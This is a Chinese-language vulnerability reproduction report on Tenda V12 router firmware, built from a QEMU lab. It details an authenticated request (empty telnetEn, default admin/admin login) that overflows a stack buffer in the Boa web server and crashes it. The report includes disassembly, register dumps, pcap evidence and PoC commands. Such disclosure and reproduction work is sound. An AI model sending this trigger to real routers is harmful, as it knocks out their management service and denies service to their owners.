# VULN-v12-bof4-formsettelnet —— Tenda V12 V56.1.1.11 `/boaform/formSetTelnet` 错误响应 cJSON 串栈溢出（Boa 崩溃）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；
  MIPS32 大端 / uClibc 0.9.33；镜像 digest `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮（第四轮）复核 v12misc 线转交的线索「已登录 POST `formSetTelnet` /
  `formSetIP` 成功路径使 boa SIGSEGV（qemu `-strace` 见 `si_signo=SIGSEGV,
  si_addr=0x7d003620`）」。复核结论：`formSetTelnet` 的崩溃是**请求触发的栈缓冲区溢出**
  （`strcpy` 把 cJSON 错误响应写进 0x40 字节局部缓冲，越过 saved `$fp`/`$ra`）；
  崩溃分支不是「成功路径」，而是**错误响应路径**（见 §7）。`formSetIP` 的崩溃是另一回事
  （`SIGBUS`，见 §7）。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 `formSetTelnet`
  （`0x4c3338`，URL `/boaform/formSetTelnet`，注册于 `0x425d64` 的
  `boaFormDefine("formSetTelnet", formSetTelnet)`）
- 触发：管理员登录（默认 `admin`/`admin`）后，向 `/boaform/formSetTelnet` POST
  **空/缺失的 `telnetEn`**（PoC 发送 `telnetEn=&submit-url=/telnet.asp`）：
  - 观测：请求**没有任何响应字节**，TCP 连接被对端 FIN 关闭；随后 3 次
    `GET /admin/login.asp` 全部被 RST/连接失败 → Boa 进程已死
- 机制（反汇编 + 动态寄存器双证）：
  - `formSetTelnet` 的错误响应用 cJSON 组装
    `{"errCode":1,"errStatus":"<消息>"}`，`cJSON_Print` 的结果经
    **无界 `strcpy`（`0x4c37a8`，strcpy 实体 `0x4cf420`）** 拷进 `$fp+0xac` 的
    **0x40 字节**局部缓冲（`memset` @`0x4c33a0`）。
  - 空 `telnetEn` 走 `0x4c3400` 的 `memcpy($fp+0x28, "The configuration parameter
    is invalid!", 0x28)`，随后 `0x4c36cc` 组装 cJSON，`cJSON_Print` 输出 **74 字符**
    （+NUL 共 75 字节）：
    `{\n\t"errCode":\t1,\n\t"errStatus":\t"The configuration parameter is invalid!"\n}`
  - 缓冲区起点 `$fp+0xac` 到 saved `$fp`（`$fp+0xf0`）偏移 **0x44 = 68**，到 saved `$ra`
    （`$fp+0xf4`）偏移 **0x48 = 72**。75 字节把 saved `$fp` 覆盖为 `0x69642122`
    （`"id!\""`）、saved `$ra` 前三字节覆盖为 `0x0a7d00`（`"\n}"`+NUL，第 4 字节留旧值
    `0x20`）→ `0x0a7d0020`。
  - 函数尾声（`0x4c3810`）`lw $fp,0xf0($sp); lw $ra,0xf4($sp); ... jr $ra` → 跳到
    `0x0a7d0020`，SIGSEGV（qemu gdbstub 实测 `PC=$ra=0x0a7d0020`，`si_code=SEGV_MAPERR`）。
- 证据（本目录）：
  - `evidence/VULN-v12-bof4-formsettelnet.pcap` —— 79 帧真实抓包（22,196 字节，sha256
    `9bce9def225cc0dad4315b233028092428582abcc950b5e25468cb578a2bd993`）
  - `poc/vuln-v12-bof4-formsettelnet.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含静态反汇编、动态寄存器证据、pcap 逐帧摘要、阈值与边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80 与管理员会话（`boa.conf` 的
  `Auth /boaform/admin /var/boaUser.passwd` 把未登录请求拦到登录页，handler 不执行）。
  登录 `POST /boaform/admin/formLogin`
  （`save=Login&username=admin&password=admin`）→ `301 easySet.html`；Boa 按**源 IP** 记授权，
  不设 cookie。默认凭据来自 `/etc/config_default.xml` 的 `SUSER_NAME`/`SUSER_PASSWORD`。
- **请求门控与可触发分支**（按反汇编，全部在登录后到达）：
  - `boaGetVar(req, "telnetEn", "")`（`0x4c33e0`，名串 `0x5094a8`，默认空串 `0x508614`）→ `0x1c($fp)`。
  - 首字节为 0（空/缺省）→ `0x4c3400`：`memcpy($fp+0x28, "The configuration parameter
    is invalid!", 0x28)` → 跳 `0x4c36cc` 的 cJSON 错误响应尾巴（**不依赖 MIB 状态**）。
  - 首字节 `'1'`/`'0'` → `mib_chain_get(0x164, 0, $fp+0x8c)`（`0x4c3478`）；本镜像链 0x164
    为空（返回 0）→ `0x4c3490`：`memcpy(..., "Configuration error, please try again!", 0x27)`
    → 同一 `0x4c36cc` 尾巴（该 JSON 为 73 字符，同样溢出，saved `$ra` → `0x7d003620`）。
  - 首字节既不是 `'1'` 也不是 `'0'` → `0x4c353c`：同样 `"The configuration parameter is
    invalid!"` → 同一尾巴。
  - 成功路径（链存在、值变化/无变化）只组装 `errCode`（JSON `{\n\t"errCode":\t0\n}` 17 字符）→ **不溢出**。
  - 本 PoC 采用**空 `telnetEn`** 分支：它在 `mib_chain_get` 之前，完全不依赖镜像的 MIB 状态，
    属于请求参数可控的触发面。
- 证据强度边界（如实）：
  - 证明的是**内存破坏（栈缓冲区溢出）→ 进程崩溃（DoS）**：溢出把 saved `$fp`/`$ra`
    覆盖，`jr $ra` 跳到非法地址 `0x0a7d0020`。
  - **溢出字节是固定的 cJSON 错误文本**（`errCode` 数字 + `errStatus` 文案），请求只控制
    「是否溢出」，不控制溢出内容 → **不声称 RCE / 控制流劫持**。`$ra` 的最后一个字节
    来自栈上旧值（两次实测均 `0x20`），也无法由请求选择。
  - 崩溃后容器**不会**自动拉起 Boa（entry.sh supervisor 的 grep 自匹配 bug，见 §3 差异 3），
    复跑需 `docker restart`。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像 tag 按脱敏约定不在交付件中出现；`docker images --format '{{.Repository}}:{{.Tag}}' |
  grep ':56.1.1.11$'` 自发现）。
- 启动：`docker run -itdP --name <name> <image>`（`-P` 每次分配不同宿主端口，
  `docker port <name> 80/tcp` 现查；容器无提权参数）。就绪约 1–2 秒。
- 与真实设备的差异（均为仿真垫片，厂商 `boa` 原样未改）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁，MIB 只播种了
     `SUSER_NAME`/`SUSER_PASSWORD` 等少数项（链 0x164 为空）——所以 `'0'/'1'` 分支会走
     "Configuration error" 文案；而 PoC 用的空 `telnetEn` 分支在链读取之前，不依赖这一点。
  3. **崩溃后 Boa 不会被 entry.sh 的 supervisor 拉起**：判活
     `ps | grep 'qemu-mips-static /bin/boa'` 会匹配到 grep 自身命令行，`grep -q` 恒为 0。
     复跑前必须 `docker restart`。
  4. `docker restart` 之后 `-P` 的宿主端口可能变化，重启后必须重新 `docker port` 取端口。

## 4. 复现步骤（可重跑）

```bash
# 0) 起新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 返回 200

# 1) 单独跑 PoC（自带基线 + 登录 + 对照 + 触发；末态容器内 Boa 已死）
REPRO_NONCE=RV-local-0000000000000006 \
  python3 poc/vuln-v12-bof4-formsettelnet.py --target "http://127.0.0.1:$PORT"

# 2) 抓包 + 跑 PoC + 归档 + 回写 MANIFEST（macOS 手工抓包路径）
KIT=/path/to/vul/kit
export PATH=/path/to/build/work/bin:$PATH     # Darwin 没有 timeout(1)，需要 GNOME timeout 垫片
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-bof4-formsettelnet \
     --port "$PORT" --iface lo0 --max-secs 30
#   记下 STARTED 行的 nonce
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx
REPRO_NONCE=$NONCE python3 poc/vuln-v12-bof4-formsettelnet.py --target "http://127.0.0.1:$PORT"
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-bof4-formsettelnet --summary
python3 <coord>/withlock.py bash "$KIT/scripts/capture-pcap.sh" archive \
     VULN-v12-bof4-formsettelnet evidence/VULN-v12-bof4-formsettelnet.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-bof4-formsettelnet

# 3) 重启容器、取新端口，用同一 nonce 复核并回写 MANIFEST
docker restart v12lab ; PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 200
python3 <coord>/withlock.py bash "$KIT/scripts/repro-verify.sh" \
     poc/vuln-v12-bof4-formsettelnet.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-bof4-formsettelnet --nonce "$NONCE" --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-bof4-formsettelnet.pcap`，79 帧，22,196 字节，sha256
  `9bce9def225cc0dad4315b233028092428582abcc950b5e25468cb578a2bd993`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 57028`，
  2026-12-19T05:33:25Z → 2026-12-19T05:33:52Z，tag `VULN-v12-bof4-formsettelnet`，
  nonce `RV-30d087734e38c802f1f6bbb5`
- nonce 出现 8 次（8 个 HTTP 请求各带 `X-Repro-Nonce: RV-30d087734e38c802f1f6bbb5`）
- HTTP 请求（tshark `-Y http.request`）：

  | frame | stream | 请求 | 结果 |
  |---|---|---|---|
  | 5 | 0 | `GET /admin/login.asp` | 9: `200` |
  | 17 | 1 | `POST /boaform/admin/formLogin` | 21: `301` |
  | 29 | 2 | `POST /boaform/formSetLanIpv6`（对照） | 33: `200` |
  | 41 | 3 | `GET /admin/login.asp`（对照后存活确认） | 45: `200` |
  | 53 | 4 | `POST /boaform/formSetTelnet`（触发，`telnetEn=`） | **无 HTTP 响应**；55: 服务端 FIN |
  | 63 | 5 | `GET /admin/login.asp`（死探针 1） | 65: RST |
  | 70 | 6 | `GET /admin/login.asp`（死探针 2） | 72: RST |
  | 77 | 7 | `GET /admin/login.asp`（死探针 3） | 79: RST |

  说明：帧 53 的触发请求发出后，Boa 没有写回任何字节就被 SIGSEGV 杀死（帧 55 FIN），
  后续三条探针只拿到 RST → 进程已死。这就是「200 ≠ 成功」意义上的反面对照：**对照请求**
  （另一个 handler）得到 200 且 Boa 存活，而触发请求连响应都没有。

### 5.2 动态：gdbstub 抓到的崩溃现场（SIGSEGV 的寄存器）

为确认「SIGSEGV 是请求触发的内存破坏还是别的」，在容器里改用
`qemu-mips-static -g 12345 /bin/boa`（qemu gdbstub），宿主机经
`docker exec -i v12c /busybox nc 127.0.0.1 12345` 说 gdb RSP：`c` 放行后发登录 + 触发请求，
在第一个 `T0b`（`SIGSEGV`）停下读 `g` 包寄存器。实测（空 `telnetEn` 触发）：

```
reg[30] ($fp) = 0x69642122     -> 内存字节 'i','d','!','"'
reg[31] ($ra) = 0x0a7d0020     -> 内存字节 '\n','}',0x00,旧值 0x20
reg[37] (PC)  = 0x0a7d0020     -> 与 $ra 相同：jr $ra 跳到了非法地址
reg[28] ($gp) = 0x00533440     (与 formSetTelnet 的 gp 一致)
```

这三组值正好是 74 字符错误 JSON 的末尾字节：

- `json[68:72] = 'i','d','!','"'` = `0x69642122` → saved `$fp`（`$fp+0xf0`）
- `json[72:74] = '\n','}'`，加 `strcpy` 的 NUL → `$ra` 低三字节 `0x0a7d00`，第 4 字节留栈上旧值
  `0x20` → `0x0a7d0020`

对照：`telnetEn=1`（或 `telnetEn=x`，本镜像链 0x164 为空 → "Configuration error, please try
again!" 文案，JSON 73 字符）的 gdbstub 现场为
`$fp=0x6e21220a`（`'n','!','"','\n'`）、`PC=$ra=0x7d003620` —— **正是 v12misc 线索里
`si_addr=0x7d003620` 的那个地址**，对应同一溢出尾巴的另一条文案（`json[68:72]='n!"\n'`、
`json[72:74]='}'+NUL`，旧字节 `0x36,0x20` 拼成 `0x7d003620`）。两条路径同属一个 bug。

`-strace` 观测亦一致：触发请求在 `read(7,..161)` 读到请求体、进 handler、两次 configd ipc
与 `flock(/var/run/configd.pid)` 之后，直接出现
`--- SIGSEGV {si_signo=SIGSEGV, si_code=1, si_addr=0x7d003620} ---`（随后是 boa 自带
sigsegv handler `0x41da1c` 的两次 syslog 尝试，进程死亡），期间没有任何 `write(7,...)`
响应写出。

### 5.3 静态（反汇编，`/bin/boa`；gp=0x533440 于本 handler）

帧与缓冲（`formSetTelnet` @ `0x4c3338`，size 1264）：

```
0x4c3344  addiu $sp,$sp,-0xf8
0x4c3348  sw    $ra,0xf4($sp)
0x4c334c  sw    $fp,0xf0($sp)
0x4c3350  move  $fp,$sp
0x4c3378  memset($fp+0x28, 0, 0x64)   ; 错误消息缓冲
0x4c33a0  memset($fp+0xac, 0, 0x40)   ; 响应缓冲(CJSON 打印串)  ← 溢出点
0x4c3454  memset($fp+0x8c, 0, 0x1d)   ; mib chain 0x164 记录
```

调用链（关键地址）：

```
0x4c33e0  boaGetVar(req,"telnetEn","") -> 0x1c($fp)
0x4c33f4  lbu   0x1c($fp) 首字节;  ==0 -> 0x4c3400 (invalid 文案)
0x4c3410  memcpy($fp+0x28, 0x5094b4 "The configuration parameter is invalid!", 0x28)
0x4c3434  b 0x4c36cc
        ; =='1'/'0': 0x4c3478 mib_chain_get(0x164,0,$fp+0x8c)==0 -> 0x4c3490
        ;    memcpy($fp+0x28, 0x5094dc "Configuration error, please try again!", 0x27)
        ; 其它值: 0x4c353c 同 invalid 文案
0x4c36cc  cJSON_CreateObject()                 ; 0x4cc5ec
0x4c36f8  cJSON_CreateNumber(1.0)              ; 0x4cc428, 常量双 0x3ff00000/0x00000000
0x4c3720  cJSON_AddItemToObject(obj,"errCode",num)   ; 0x4cba70
0x4c373c  cJSON_CreateString($fp+0x28)         ; 0x4cc4dc
0x4c3764  cJSON_AddItemToObject(obj,"errStatus",str)
0x4c377c  cJSON_Print(obj) -> 0x24($fp)        ; 0x4c9320
0x4c37a8  strcpy($fp+0xac, 0x24($fp))          ; 0x4cf420  ← 无长度检查
0x4c37c8  boaWrite(req,"%s",$fp+0xac)          ; 0x423fa4
0x4c37e0  cJSON_Delete(obj)
0x4c37f8  free(0x24($fp))                      ; GOT -0x72a0
0x4c3810  move $sp,$fp; lw $ra,0xf4($sp); lw $fp,0xf0($sp); addiu $sp,0xf8; jr $ra
```

长度核算：

| 文案 | 消息长 | cJSON_Print 输出长 | 写入总字节（含 NUL） | `json[68:72]`（saved `$fp`） | `json[72..]`（saved `$ra`） |
|---|---|---|---|---|---|
| `The configuration parameter is invalid!` | 39 | 74 | 75 | `'i','d','!','"'` = `0x69642122` | `'\n','}',0` → `0x0a7d0020` |
| `Configuration error, please try again!` | 38 | 73 | 74 | `'n','!','"','\n'` = `0x6e21220a` | `'}',0` → `0x7d003620` |
| 成功路径 `errCode` only | — | 17 | 18 | 不溢出 | 不溢出 |

偏移核算：`0xf0 - 0xac = 0x44 = 68`（saved `$fp`）；`0xf4 - 0xac = 0x48 = 72`（saved `$ra`）。
64 字节缓冲（`0x40`）比 saved `$fp` 边界少 4 字节，任何 ≥68 字符的响应串都会踩到 saved `$fp`。

## 6. 根因

`formSetTelnet` 在错误响应路径上把 `cJSON_Print` 生成的 JSON 文本（其中 `errStatus` 字段包含
38–39 字节的错误文案，整体 73–74 字符）用**无界 `strcpy`** 拷入 `0x40` 字节的栈上响应缓冲
（`$fp+0xac`，`memset` 大小 0x40）；缓冲之后到 saved `$fp` 只有 4 字节（`$fp+0xf0`），到
saved `$ra` 8 字节（`$fp+0xf4`）。任何走错误 JSON 的请求都把 saved `$fp`/`$ra` 乃至更远的栈
内容覆写，函数返回时 `jr $ra` 跳进非法地址。

这个 bug 与请求里的字符串长度无关（不像前几条 `strcpy(dst, boaGetVar(...))` 溢出）：**溢出
内容是固定的 JSON 文本**，请求参数只决定走不走错误响应路径（空 `telnetEn`、非法值、链缺失）。

## 7. 与 v12misc 线索的关系（含 `formSetIP` 定性）

- 线索原文：「已登录 POST `formSetTelnet` / `formSetIP` 成功路径使 boa SIGSEGV（strace 见
  `si_signo=SIGSEGV, si_addr=0x7d003620`）」。
- **`formSetTelnet`**：核实为真实、请求可触发的栈缓冲区溢出（本报告交付）。
  但崩溃**不在「成功路径」**：该镜像 MIB 链 0x164 为空，`mib_chain_get` 返回 0，只要走到
  `'0'/'1'` 比较分支都会落到 "Configuration error, please try again!" 的 cJSON 尾巴（这就是
  `si_addr=0x7d003620` 那条）；而**空 `telnetEn`** 在 `mib_chain_get` 之前就落到
  "The configuration parameter is invalid!" 的同一尾巴（PoC 用的这条），完全由请求参数决定。
  成功路径（链存在时）的 JSON 只有 17 字符，不溢出。
- **`formSetIP`** → 注册于 `0x425e04`，handler 是 `formSetReservedIP` @ `0x47805c`。
  实测（`action=add&hostMac=00:11:22:33:44:55&hostIp=192.168.1.10`）确实也让 Boa 崩溃，
  但**不是同一类内存破坏**：qemu gdbstub 停在 `0x478384` 的 `lw $t8,($t8)`，`$t8 = $fp+0x52`
  （2 字节对齐，非 4 字节对齐）→ MIPS 地址错误 → `SIGBUS`（GDB 信号号 10），Boa 的
  `sigbus` handler（`0x41daec`）记录后退出。这不是写越界/可控数据，也没有内存破坏原语；
  更像编译器把 `inet_pton(AF_INET, hostIp, $fp+0x52)` 的目标当成对齐字来读造成的
  unaligned access（qemu-user 直接抛 SIGBUS；真实内核/CPU 是否同样触发未验证）。
  按「非内存破坏/不可利用」写入覆盖台账 `coverage-v12bof.md`，不交付 PASS。

## 8. 边界与未做事项

- **不声称 RCE**：溢出字节固定为 cJSON 错误文本，`$ra` 的后两字节来自栈上旧值，攻击者无法
  用请求内容规划返回地址；实测只得 `0x0a7d0020` / `0x7d003620` 这类固定跳转（未映射地址，
  SEGV_MAPERR）。
- 需要管理员会话（登录 admin/admin 或等价 IP 授权）才能到达 handler（与之前各条一致）。
- 本镜像 MIB 链 0x164 为空是仿真垫片造成（configd 极简播种）；本 PoC 特意选用不依赖该
  0x164 链的空 `telnetEn` 分支，使触发只由请求参数决定。
- 未做：同类的 cJSON 错误响应 `strcpy` 模式是否还出现在其它 handler（未逐一枚举）；
  空 `telnetEn` 之外是否还有能把「长度更可控的内容」带进 `errStatus` 的路径（未找到）。
- `formSetReservedIP`（formSetIP）的 unaligned `lw` 是否在真实硬件/内核上崩溃未验证；本环境
  结论仅为 qemu-user 下 SIGBUS。
